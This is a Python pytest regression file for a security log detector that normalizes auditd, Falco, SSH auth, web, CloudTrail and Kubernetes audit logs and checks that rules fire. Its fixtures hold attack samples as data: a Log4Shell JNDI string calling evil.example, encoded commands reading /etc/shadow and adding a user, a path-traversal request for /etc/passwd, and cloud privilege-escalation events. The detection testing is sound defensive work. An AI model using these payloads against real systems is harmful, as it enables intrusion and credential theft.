"""P0/P1 섀도 실측 결함 수정 회귀 테스트 (2-Strike 결정적 게이트)."""

from __future__ import annotations

import json
import subprocess
import sys
from pathlib import Path

import pytest

ROOT = Path(__file__).resolve().parents[1]
RULES_DIR = ROOT / "artex-shield" / "rules" / "sigma"
THRESH_PATH = ROOT / "artex-shield" / "rules" / "thresholds.yml"
RUST_BIN = ROOT / "rust" / "artex-log-matcher" / "target" / "release" / "artex-log-matcher"

sys.path.insert(0, str(ROOT / "artex-shield"))
from engine.detector import SigmaDetector as Detector  # noqa: E402
from engine.normalize import NormalizeOptions, detect_format, normalize_file  # noqa: E402


def _detect(events: list[dict]) -> set[str]:
    det = Detector(RULES_DIR, THRESH_PATH)
    return {a.rule_id for a in det.evaluate_events(events)}


def test_p0_1_cli_normalize_auditd_and_falco_no_crash(tmp_path: Path) -> None:
    audit_file = tmp_path / "sample.audit.log"
    audit_file.write_text(
        "type=PROCTITLE msg=audit(1723042099.699:13369): proctitle=7375646F00636174002F6574632F736861646F77\n",
        encoding="utf-8",
    )
    falco_file = tmp_path / "sample.falco.log"
    falco_file.write_text(
        "12:18:18.691725165: Notice A shell was spawned in a container with an attached terminal "
        "(evt_type=execve user=root process=bash parent=runc command=bash -il container_id=7a2566e8e462 k8s_ns=default k8s_pod_name=pod-1)\n",
        encoding="utf-8",
    )

    for fmt, src in [("auditd", audit_file), ("falco", falco_file), ("auto", audit_file), ("auto", falco_file)]:
        out_path = tmp_path / f"out_{fmt}_{src.name}.jsonl"
        proc = subprocess.run(
            [
                sys.executable, "-m", "artex_shield", "normalize",
                "--format", fmt, "--host", "prod-node-1",
                "--input", str(src), "--out", str(out_path), "--quiet",
            ],
            cwd=str(ROOT),
            capture_output=True,
            text=True,
        )
        assert proc.returncode == 0, f"CLI crashed for {fmt}/{src.name}: {proc.stderr}"
        lines = [json.loads(l) for l in out_path.read_text(encoding="utf-8").splitlines() if l.strip()]
        assert len(lines) == 1
        assert lines[0]["host"] == "prod-node-1"


def test_p1_3_syslog_auth_nginx_kv_apache_error_and_falco_text(tmp_path: Path) -> None:
    ssh_log = tmp_path / "auth.log"
    ssh_log.write_text(
        "Dec 10 06:55:46 LabSZ sshd[24200]: Failed password for invalid user webmaster from 198.51.100.10 port 38926 ssh2\n"
        "Dec 10 06:55:47 LabSZ sshd[24201]: pam_unix(sshd:auth): authentication failure; logname= uid=0 rhost=198.51.100.10 user=root\n"
        "Dec 10 06:55:48 LabSZ sshd[24202]: Accepted publickey for ops from 198.51.100.20 port 51234 ssh2\n",
        encoding="utf-8",
    )
    assert detect_format(ssh_log) == "syslog-auth"
    res_ssh = normalize_file(ssh_log, "auto")
    assert len(res_ssh.events) == 3
    assert [e["event_type"] for e in res_ssh.events] == ["auth_failed", "auth_failed", "auth_success"]
    assert res_ssh.events[0]["src_ip"] == "198.51.100.10"

    nginx_kv = tmp_path / "nginx_kv.log"
    nginx_kv.write_text(
        'site="app.example" server="10.0.0.1" src_ip="203.0.113.5" user="-" '
        'time_local="15/Dec/2021:01:34:46 +0000" status="404" bytes_out="546" '
        'http_user_agent="${jndi:ldap://evil.example/a}" uri_query="-" uri_path="/admin" http_method="GET"\n',
        encoding="utf-8",
    )
    assert detect_format(nginx_kv) == "web-access"
    res_kv = normalize_file(nginx_kv, "auto")
    assert any(e["event_type"] == "web_access" and e["status_code"] == "404" for e in res_kv.events)
    assert any(e["event_type"] == "web_exploit_attempt" for e in res_kv.events)
    assert "R25" in _detect(res_kv.events)

    apache_err = tmp_path / "apache_err.log"
    apache_err.write_text(
        "[Sun Dec 04 04:47:44 2005] [error] [client 192.0.2.5] mod_jk child workerEnv in error state 6\n",
        encoding="utf-8",
    )
    assert detect_format(apache_err) == "web-access"
    res_ap = normalize_file(apache_err, "auto")
    assert len(res_ap.events) == 1
    assert res_ap.events[0]["event_type"] == "web_error"


def test_p1_4_mitre_attack_coverage_cloudtrail_k8s_auditd_web(tmp_path: Path) -> None:
    # 1) CloudTrail: ConsoleLogin failure -> R02, BatchGetSecretValue -> R09, CreatePolicyVersion(*) -> R13, CreateRole(ext) -> R13, SendSSHPublicKey -> R12
    ct_records = []
    for i in range(6):
        ct_records.append({
            "eventTime": f"2026-12-25T10:00:0{i}Z",
            "eventSource": "signin.amazonaws.com",
            "eventName": "ConsoleLogin",
            "sourceIPAddress": "198.51.100.55",
            "userIdentity": {"userName": "admin"},
            "responseElements": {"ConsoleLogin": "Failure"},
            "errorMessage": "Failed authentication",
        })
    for i in range(6):
        ct_records.append({
            "eventTime": f"2026-12-25T10:01:0{i}Z",
            "eventSource": "secretsmanager.amazonaws.com",
            "eventName": "BatchGetSecretValue",
            "sourceIPAddress": "198.51.100.56",
            "userIdentity": {"arn": "arn:aws:iam::111122223333:role/app"},
        })
    ct_records.append({
        "eventTime": "2026-12-25T10:02:00Z",
        "eventSource": "iam.amazonaws.com",
        "eventName": "CreatePolicyVersion",
        "sourceIPAddress": "198.51.100.57",
        "userIdentity": {"accountId": "111122223333", "arn": "arn:aws:iam::111122223333:user/u1"},
        "requestParameters": {
            "policyDocument": json.dumps({"Version": "2012-10-17", "Statement": [{"Effect": "Allow", "Action": "*", "Resource": "*"}]})
        },
    })
    ct_records.append({
        "eventTime": "2026-12-25T10:02:05Z",
        "eventSource": "iam.amazonaws.com",
        "eventName": "CreateRole",
        "sourceIPAddress": "198.51.100.58",
        "recipientAccountId": "111122223333",
        "userIdentity": {"accountId": "111122223333"},
        "requestParameters": {
            "assumeRolePolicyDocument": json.dumps({"Version": "2012-10-17", "Statement": [{"Effect": "Allow", "Action": "sts:AssumeRole", "Principal": {"AWS": "arn:aws:iam::999988887777:root"}}]})
        },
    })
    for i in range(4):
        ct_records.append({
            "eventTime": f"2026-12-25T10:03:0{i}Z",
            "eventSource": "ec2-instance-connect.amazonaws.com",
            "eventName": "SendSSHPublicKey",
            "sourceIPAddress": "198.51.100.59",
            "userIdentity": {"arn": "arn:aws:iam::111122223333:user/u2"},
        })
    ct_path = tmp_path / "ct.json"
    ct_path.write_text(json.dumps({"Records": ct_records}), encoding="utf-8")
    ct_res = normalize_file(ct_path, "cloudtrail")
    ct_rules = _detect(ct_res.events)
    assert {"R02", "R09", "R12", "R13"}.issubset(ct_rules), f"Missing CloudTrail rules: {ct_rules}"

    # 2) K8s Audit: Privileged Pod + CronJob -> R23, anonymous 403 scan -> R03
    k8s_recs = [
        {
            "kind": "Event", "apiVersion": "audit.k8s.io/v1", "verb": "create",
            "requestReceivedTimestamp": "2026-12-25T11:00:00Z",
            "user": {"username": "dev"}, "sourceIPs": ["203.0.113.11"],
            "objectRef": {"resource": "pods", "namespace": "default", "name": "priv-pod"},
            "requestObject": {"spec": {"containers": [{"name": "c", "securityContext": {"privileged": True}}]}},
            "responseStatus": {"code": 201},
        },
        {
            "kind": "Event", "apiVersion": "audit.k8s.io/v1", "verb": "create",
            "requestReceivedTimestamp": "2026-12-25T11:00:05Z",
            "user": {"username": "dev"}, "sourceIPs": ["203.0.113.12"],
            "objectRef": {"resource": "cronjobs", "namespace": "default", "name": "backdoor-cron"},
            "responseStatus": {"code": 201},
        },
    ] + [
        {
            "kind": "Event", "apiVersion": "audit.k8s.io/v1", "verb": "get",
            "requestURI": f"/secret-{i}",
            "requestReceivedTimestamp": f"2026-12-25T11:01:0{i}Z",
            "user": {"username": "system:anonymous", "groups": ["system:unauthenticated"]},
            "sourceIPs": ["203.0.113.13"],
            "responseStatus": {"code": 403},
        }
        for i in range(6)
    ]
    k8s_path = tmp_path / "k8s.json"
    k8s_path.write_text(json.dumps({"items": k8s_recs}), encoding="utf-8")
    k8s_res = normalize_file(k8s_path, "k8s-audit")
    k8s_rules = _detect(k8s_res.events)
    assert {"R03", "R23"}.issubset(k8s_rules), f"Missing K8s rules: {k8s_rules}"

    # 3) Linux auditd: /etc/shadow -> R07, useradd -> R13, ssh_config -> R19
    au_path = tmp_path / "au.log"
    au_path.write_text(
        "type=PROCTITLE msg=audit(1723042099.699:1): proctitle=636174002F6574632F736861646F77\n"
        "type=PROCTITLE msg=audit(1723042100.100:2): proctitle=75736572616464006D616C776172655F75736572\n"
        'type=PATH msg=audit(1723042101.100:3): item=0 name="/etc/ssh/ssh_config" nametype=CREATE\n',
        encoding="utf-8",
    )
    au_res = normalize_file(au_path, "auditd")
    au_rules = _detect(au_res.events)
    assert {"R07", "R13", "R19"}.issubset(au_rules), f"Missing auditd rules: {au_rules}"

    # 4) Web LFI -> R25
    lfi_path = tmp_path / "lfi.log"
    lfi_path.write_text(
        '154.16.165.133 - - [20/Aug/2021:08:10:15 +0000] "GET /?page=../../../../../../etc/passwd HTTP/2.0" 200 3119 "-" "Mozilla/5.0"\n',
        encoding="utf-8",
    )
    lfi_res = normalize_file(lfi_path, "web-access")
    assert "R25" in _detect(lfi_res.events)
